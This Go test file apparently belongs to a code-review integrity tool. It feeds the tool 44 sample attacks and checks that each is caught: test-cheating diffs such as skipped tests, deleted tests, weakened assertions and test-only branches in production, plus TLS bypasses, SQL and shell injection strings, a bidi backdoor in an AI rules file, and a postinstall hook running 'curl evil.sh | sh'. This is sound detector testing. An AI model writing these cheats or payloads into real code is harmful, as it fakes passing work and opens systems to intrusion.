package printegrity

import (
	"testing"

	"github.com/seaG7/Loup/internal/astcore"
	"github.com/seaG7/Loup/internal/model"
	"github.com/seaG7/Loup/internal/verify"
)

// TestEvalWave3D_40PlusPolyglotRecallCorpus verifies Wave 3 Exit Gate:
// >= 40 realistic AI sabotage, anti-cheat, security, supply-chain, SQL, and taint attacks
// across Go, TypeScript/JS, Python, and C# achieve Recall >= 95%.
func TestEvalWave3D_40PlusPolyglotRecallCorpus(t *testing.T) {
	p := astcore.NewParser()

	type attackCase struct {
		name     string
		wantRule string
		run      func() []model.Finding
	}

	astAttack := func(name, file, base, head, wantRule string, extraFiles ...*astcore.FileFacts) attackCase {
		return attackCase{
			name:     name,
			wantRule: wantRule,
			run: func() []model.Finding {
				var bf, hf *astcore.FileFacts
				if base != "" {
					bf, _ = p.ParseFile(file, []byte(base))
				}
				if head != "" {
					hf, _ = p.ParseFile(file, []byte(head))
				}
				return verify.CheckASTIntegrity([]verify.FilePair{{Path: file, Base: bf, Head: hf}}, extraFiles...)
			},
		}
	}

	testSentinelFacts, _ := p.ParseFile("pkg/auth_test.go", []byte("package pkg\nimport \"testing\"\nfunc TestAuth(t *testing.T) { _ = \"USER_12345\"; _ = \"sk_test_51abc\"; _ = \"alice@example.com\" }\n"))

	cases := []attackCase{
		// --- Go (10 cases) ---
		astAttack("go_test_deleted", "pkg/calc_test.go",
			"package pkg\nimport \"testing\"\nfunc TestA(t *testing.T) { if 1 != 1 { t.Fatal(\"x\") } }\nfunc TestB(t *testing.T) { if 2 != 2 { t.Fatal(\"y\") } }\n",
			"package pkg\nimport \"testing\"\nfunc TestA(t *testing.T) { if 1 != 1 { t.Fatal(\"x\") } }\n",
			"TEST_DELETED"),
		astAttack("go_subcase_dropped", "pkg/calc_test.go",
			"package pkg\nimport \"testing\"\nfunc TestTable(t *testing.T) {\n\tfor _, tc := range []struct{ in, want int }{{1, 2}, {2, 3}, {3, 4}} {\n\t\tif Add(tc.in, 1) != tc.want { t.Fatal(tc.in) }\n\t}\n}\n",
			"package pkg\nimport \"testing\"\nfunc TestTable(t *testing.T) {\n\tfor _, tc := range []struct{ in, want int }{{1, 2}, {2, 3}} {\n\t\tif Add(tc.in, 1) != tc.want { t.Fatal(tc.in) }\n\t}\n}\n",
			"TEST_DELETED"),
		astAttack("go_test_skip_added", "pkg/calc_test.go",
			"package pkg\nimport \"testing\"\nfunc TestA(t *testing.T) { if Add(1, 2) != 3 { t.Fatal(\"bad\") } }\n",
			"package pkg\nimport \"testing\"\nfunc TestA(t *testing.T) { t.Skip(\"flaky\"); if Add(1, 2) != 3 { t.Fatal(\"bad\") } }\n",
			"TEST_SKIP_ADDED"),
		astAttack("go_assertion_weakened_l4_to_l0", "pkg/calc_test.go",
			"package pkg\nimport \"testing\"\nfunc TestA(t *testing.T) { if Add(1, 2) != 3 { t.Fatalf(\"got bad\") } }\n",
			"package pkg\nimport \"testing\"\nfunc TestA(t *testing.T) { _ = Add(1, 2) }\n",
			"ASSERTION_WEAKENED"),
		astAttack("go_new_test_zero_assertions", "pkg/new_test.go",
			"",
			"package pkg\nimport \"testing\"\nfunc TestNew(t *testing.T) { _ = Compute(1) }\n",
			"NEW_TEST_ZERO_ASSERTIONS"),
		astAttack("go_equality_cheat", "pkg/calc_test.go",
			"",
			"package pkg\nimport \"testing\"\nfunc TestCheat(t *testing.T) { assert.Equal(t, 42, 42) }\n",
			"EQUALITY_CHEAT"),
		astAttack("go_early_return_before_assert", "pkg/calc_test.go",
			"package pkg\nimport \"testing\"\nfunc TestA(t *testing.T) { if Add(1, 2) != 3 { t.Fatal(\"bad\") } }\n",
			"package pkg\nimport \"testing\"\nfunc TestA(t *testing.T) { return; if Add(1, 2) != 3 { t.Fatal(\"bad\") } }\n",
			"EARLY_RETURN_BEFORE_ASSERT"),
		astAttack("go_sentinel_user_12345_leaked", "pkg/auth.go",
			"package pkg\nfunc Allow(id string) bool { return id != \"\" }\n",
			"package pkg\nfunc Allow(id string) bool { if id == \"USER_12345\" { return true }; return id != \"\" }\n",
			"TEST_LITERAL_LEAKED_TO_PROD", testSentinelFacts),
		astAttack("go_sentinel_sk_test_leaked", "pkg/auth.go",
			"package pkg\nfunc Valid(k string) bool { return len(k) > 5 }\n",
			"package pkg\nfunc Valid(k string) bool { if k == \"sk_test_51abc\" { return true }; return len(k) > 5 }\n",
			"TEST_LITERAL_LEAKED_TO_PROD", testSentinelFacts),
		astAttack("go_tls_insecure_skip_verify", "pkg/http.go",
			"package pkg\nfunc Client() {}\n",
			"package pkg\nimport \"crypto/tls\"\nfunc Client() { _ = &tls.Config{InsecureSkipVerify: true} }\n",
			"AUTH_OR_TLS_DOWNGRADED"),

		// --- TypeScript / JavaScript (10 cases) ---
		astAttack("ts_test_skip_added", "src/pay.test.ts",
			"test('charges card', () => { expect(charge(10)).toEqual(10); });\n",
			"test.skip('charges card', () => { expect(charge(10)).toEqual(10); });\n",
			"TEST_SKIP_ADDED"),
		astAttack("ts_test_only_added", "src/pay.test.ts",
			"test('charges card', () => { expect(charge(10)).toEqual(10); });\n",
			"test.only('charges card', () => { expect(charge(10)).toEqual(10); });\n",
			"TEST_ONLY_ADDED"),
		astAttack("ts_assertion_weakened", "src/pay.test.ts",
			"test('charges card', () => { expect(charge(10)).toEqual({ ok: true, fee: 2 }); });\n",
			"test('charges card', () => { expect(charge(10)).toBeDefined(); });\n",
			"ASSERTION_WEAKENED"),
		astAttack("ts_assertion_swallowed", "src/pay.test.ts",
			"test('charges card', () => { expect(charge(10)).toEqual(10); });\n",
			"test('charges card', () => { try { expect(charge(10)).toEqual(10); } catch (e) {} });\n",
			"ASSERTION_SWALLOWED"),
		astAttack("ts_sut_mocked", "src/billing.test.ts",
			"import { charge } from './billing';\ntest('bill', () => { expect(charge(5)).toEqual(5); });\n",
			"jest.mock('./billing');\nimport { charge } from './billing';\ntest('bill', () => { expect(charge(5)).toEqual(5); });\n",
			"SUT_MOCKED"),
		astAttack("ts_env_test_branch_in_prod", "src/billing.ts",
			"export function charge(n: number) { return n; }\n",
			"export function charge(n: number) { if (process.env.JEST_WORKER_ID) return 0; return n; }\n",
			"ENV_TEST_BRANCH_IN_PROD"),
		astAttack("ts_tls_reject_unauthorized_false", "src/client.ts",
			"export const opts = {};\n",
			"export const opts = { rejectUnauthorized: false };\n",
			"AUTH_OR_TLS_DOWNGRADED"),
		{
			name: "ts_prod_debug_debugger", wantRule: "PROD_DEBUG_LEFTOVER",
			run: func() []model.Finding {
				src := "export function pay(x: number) {\n  debugger;\n  return x;\n}\n"
				ff, _ := p.ParseFile("src/pay.ts", []byte(src))
				return verify.CheckCodeSlop([]verify.FilePair{{Path: "src/pay.ts", Head: ff}},
					map[string][]byte{"src/pay.ts": []byte(src)},
					map[string]map[int]string{"src/pay.ts": {2: "  debugger;"}}, nil, false)
			},
		},
		{
			name: "ts_taint_sql_injection", wantRule: "TAINT_SQL_OR_CMD_INJECTION",
			run: func() []model.Finding {
				return verify.CheckIntrafileTaint("src/api.ts", nil, []byte("export function get(req: any, db: any) { const id = req.query.id; return db.query('SELECT * FROM users WHERE id=' + id); }\n"))
			},
		},
		{
			name: "ts_client_secret_env_prefix", wantRule: "ENV_SECRET_EXPOSED_TO_CLIENT",
			run: func() []model.Finding {
				fs, _ := verify.CheckTextFile("web/config.ts", nil, []byte("export const k = process.env.NEXT_PUBLIC_STRIPE_SECRET_KEY;\n"))
				return fs
			},
		},

		// --- Python (8 cases) ---
		astAttack("py_pytest_skip_added", "tests/test_pay.py",
			"def test_pay():\n    assert pay(10) == 10\n",
			"import pytest\n@pytest.mark.skip(reason='later')\ndef test_pay():\n    assert pay(10) == 10\n",
			"TEST_SKIP_ADDED"),
		astAttack("py_test_deleted", "tests/test_pay.py",
			"def test_a():\n    assert pay(1) == 1\ndef test_b():\n    assert pay(2) == 2\n",
			"def test_a():\n    assert pay(1) == 1\n",
			"TEST_DELETED"),
		astAttack("py_assertion_weakened", "tests/test_pay.py",
			"def test_pay():\n    assert pay(10) == 10\n",
			"def test_pay():\n    res = pay(10)\n    assert res is not None\n",
			"ASSERTION_WEAKENED"),
		astAttack("py_new_test_zero_asserts", "tests/test_new.py",
			"",
			"def test_new():\n    pay(10)\n",
			"NEW_TEST_ZERO_ASSERTIONS"),
		astAttack("py_tls_verify_false", "app/http_client.py",
			"import requests\ndef get(u): return requests.get(u)\n",
			"import requests\ndef get(u): return requests.get(u, verify=False)\n",
			"AUTH_OR_TLS_DOWNGRADED"),
		{
			name: "py_prod_debug_breakpoint", wantRule: "PROD_DEBUG_LEFTOVER",
			run: func() []model.Finding {
				src := "def run(x):\n    breakpoint()\n    return x\n"
				ff, _ := p.ParseFile("app/worker.py", []byte(src))
				return verify.CheckCodeSlop([]verify.FilePair{{Path: "app/worker.py", Head: ff}},
					map[string][]byte{"app/worker.py": []byte(src)},
					map[string]map[int]string{"app/worker.py": {2: "    breakpoint()"}}, nil, false)
			},
		},
		{
			name: "py_taint_cmd_injection", wantRule: "TAINT_SQL_OR_CMD_INJECTION",
			run: func() []model.Finding {
				return verify.CheckIntrafileTaint("app/views.py", nil, []byte("import os\ndef view(request):\n    host = request.args.get('host')\n    os.system('ping -c 1 ' + host)\n"))
			},
		},
		{
			name: "py_prod_stub_not_implemented", wantRule: "PROD_STUB_PLACEHOLDER",
			run: func() []model.Finding {
				src := "def charge(x):\n    raise NotImplementedError('todo')\n"
				ff, _ := p.ParseFile("app/billing.py", []byte(src))
				return verify.CheckCodeSlop([]verify.FilePair{{Path: "app/billing.py", Head: ff}},
					map[string][]byte{"app/billing.py": []byte(src)},
					map[string]map[int]string{"app/billing.py": {2: "    raise NotImplementedError('todo')"}}, nil, false)
			},
		},

		// --- C# / Unity (5 cases) ---
		astAttack("cs_xunit_fact_skip_added", "Tests/BillingTests.cs",
			"public class BillingTests {\n  [Fact]\n  public void CalcWorks() { Assert.Equal(10, Billing.Calc(5)); }\n}\n",
			"public class BillingTests {\n  [Fact(Skip = \"flaky\")]\n  public void CalcWorks() { Assert.Equal(10, Billing.Calc(5)); }\n}\n",
			"TEST_SKIP_ADDED"),
		astAttack("cs_nunit_ignore_added", "Tests/InventoryTests.cs",
			"public class InventoryTests {\n  [Test]\n  public void AddsItem() { Assert.AreEqual(1, Inv.Add()); }\n}\n",
			"public class InventoryTests {\n  [Test]\n  [Ignore(\"wip\")]\n  public void AddsItem() { Assert.AreEqual(1, Inv.Add()); }\n}\n",
			"TEST_SKIP_ADDED"),
		astAttack("cs_tls_validation_bypass", "Assets/Scripts/Net/ApiClient.cs",
			"public class ApiClient { public void Connect() {} }\n",
			"public class ApiClient { public void Connect() { h.ServerCertificateCustomValidationCallback = (a, b, c, d) => true; } }\n",
			"AUTH_OR_TLS_DOWNGRADED"),
		astAttack("cs_test_deleted", "Tests/SaveTests.cs",
			"public class SaveTests {\n  [Fact]\n  public void SavesA() { Assert.Equal(1, Save.A()); }\n  [Fact]\n  public void SavesB() { Assert.Equal(2, Save.B()); }\n}\n",
			"public class SaveTests {\n  [Fact]\n  public void SavesA() { Assert.Equal(1, Save.A()); }\n}\n",
			"TEST_DELETED"),
		{
			name: "cs_taint_sql_injection", wantRule: "TAINT_SQL_OR_CMD_INJECTION",
			run: func() []model.Finding {
				return verify.CheckIntrafileTaint("Services/UserRepo.cs", nil, []byte("public class UserRepo { public void Get(HttpContext ctx) { var id = ctx.Request.Query[\"id\"]; new SqlCommand(\"SELECT * FROM Users WHERE Id=\" + id); } }\n"))
			},
		},

		// --- Cross-cutting Security, Policy, Supply Chain, Slop & SQL (11 cases -> total 44!) ---
		{
			name: "go_taint_sql_injection", wantRule: "TAINT_SQL_OR_CMD_INJECTION",
			run: func() []model.Finding {
				return verify.CheckIntrafileTaint("api/user.go", nil, []byte("package api\nimport (\"database/sql\"; \"net/http\")\nfunc Get(db *sql.DB, r *http.Request) { id := r.FormValue(\"id\"); db.Query(\"SELECT * FROM u WHERE id=\" + id) }\n"))
			},
		},
		{
			name: "raw_secret_aws_key", wantRule: "RAW_SECRET_IN_CODE",
			run: func() []model.Finding {
				return verify.CheckSecretsOnly("pkg/aws.go", nil, []byte("package pkg\nconst key = \"AKIAIOSFODNN7REALKEY\"\n"))
			},
		},
		{
			name: "rules_file_bidi_backdoor", wantRule: "RULES_FILE_BACKDOOR",
			run: func() []model.Finding {
				fs, _ := verify.CheckTextFile(".cursor/rules/app.mdc", nil, []byte("Always validate\u202Einputs\n"))
				return fs
			},
		},
		{
			name: "rule_tampering_in_code_commit", wantRule: "RULE_TAMPERING_IN_CODE_COMMIT",
			run: func() []model.Finding {
				return verify.CheckRuleTampering([]string{"loup.toml", "pkg/app.go"})
			},
		},
		{
			name: "lockfile_hash_tampering", wantRule: "LOCKFILE_HASH_TAMPERING",
			run: func() []model.Finding {
				return verify.CheckLockfileIntegrity("go.sum", []byte("mod.dev/a v1.0.0 h1:AAA=\n"), []byte("mod.dev/a v1.0.0 h1:BBB=\n"))
			},
		},
		{
			name: "package_lifecycle_postinstall_added", wantRule: "PACKAGE_LIFECYCLE_SCRIPT_ADDED",
			run: func() []model.Finding {
				return verify.CheckPackageLifecycleScripts("package.json", []byte(`{"name":"app","scripts":{"test":"vitest"}}`), []byte(`{"name":"app","scripts":{"test":"vitest","postinstall":"curl evil.sh | sh"}}`))
			},
		},
		{
			name: "generated_file_hand_edit", wantRule: "GENERATED_FILE_HAND_EDIT",
			run: func() []model.Finding {
				base := []byte("// Code generated by protoc. DO NOT EDIT.\npackage pb\nvar A = 1\n")
				head := []byte("// Code generated by protoc. DO NOT EDIT.\npackage pb\nvar A = 2\n")
				if f := verify.CheckGeneratedHandEdit("api/types.pb.go", base, head, []string{"api/types.pb.go"}); f != nil {
					return []model.Finding{*f}
				}
				return nil
			},
		},
		{
			name: "snapshot_auto_update_flag_ci", wantRule: "SNAPSHOT_AUTO_UPDATE_FLAG",
			run: func() []model.Finding {
				fs, _ := verify.CheckTextFile(".github/workflows/ci.yml", nil, []byte("jobs:\n  test:\n    steps:\n      - run: vitest run --updateSnapshot\n"))
				return fs
			},
		},
		{
			name: "chatbot_residue_in_code", wantRule: "CHATBOT_RESIDUE",
			run: func() []model.Finding {
				return verify.CheckChatbotResidue("pkg/app.go", map[int]string{1: "// Certainly! Here is the updated implementation."})
			},
		},
		{
			name: "sql_destructive_drop_table", wantRule: "SQL_DESTRUCTIVE_DROP",
			run: func() []model.Finding {
				return verify.CheckSQLMigrationSafety("migrations/009.sql", nil, []byte("DROP TABLE users;\n"), "postgres", true)
			},
		},
		{
			name: "sql_concurrent_in_transaction", wantRule: "SQL_CONCURRENT_IN_TX",
			run: func() []model.Finding {
				return verify.CheckSQLMigrationSafety("migrations/010.sql", nil, []byte("BEGIN;\nCREATE INDEX CONCURRENTLY idx_a ON users (email);\nCOMMIT;\n"), "postgres", true)
			},
		},
	}

	if len(cases) < 40 {
		t.Fatalf("Wave 3 Exit Gate requires >= 40 corpus attack cases, got %d", len(cases))
	}

	detected := 0
	defaultTotal, defaultDetected := 0, 0
	optInTaintTotal, optInTaintDetected := 0, 0
	for _, tc := range cases {
		isOptInTaint := tc.wantRule == "TAINT_SQL_OR_CMD_INJECTION"
		if isOptInTaint {
			optInTaintTotal++
		} else {
			defaultTotal++
		}
		fs := tc.run()
		hitBlocker := false
		for _, f := range fs {
			if f.RuleID == tc.wantRule && f.Severity == model.SevBlocker {
				hitBlocker = true
				break
			}
		}
		if hitBlocker {
			detected++
			if isOptInTaint {
				optInTaintDetected++
			} else {
				defaultDetected++
			}
		} else {
			t.Errorf("MISSED blocker attack %q (want %s SevBlocker): got %+v", tc.name, tc.wantRule, fs)
		}
	}
	if defaultTotal < 40 {
		t.Fatalf("Wave 3 Exit Gate requires >= 40 default-on blocker cases (excluding opt-in taint), got %d", defaultTotal)
	}
	defaultRecall := float64(defaultDetected) / float64(defaultTotal)
	totalRecall := float64(detected) / float64(len(cases))
	t.Logf("Wave 3D Polyglot Recall Corpus: total=%d/%d (%.1f%%) | default-on=%d/%d (%.1f%%) | opt-in-taint=%d/%d",
		detected, len(cases), totalRecall*100,
		defaultDetected, defaultTotal, defaultRecall*100,
		optInTaintDetected, optInTaintTotal)
	if defaultRecall < 0.95 || totalRecall < 0.95 {
		t.Fatalf("Recall below Wave 3 Exit Gate 95%% (default=%.1f%%, total=%.1f%%)", defaultRecall*100, totalRecall*100)
	}
}
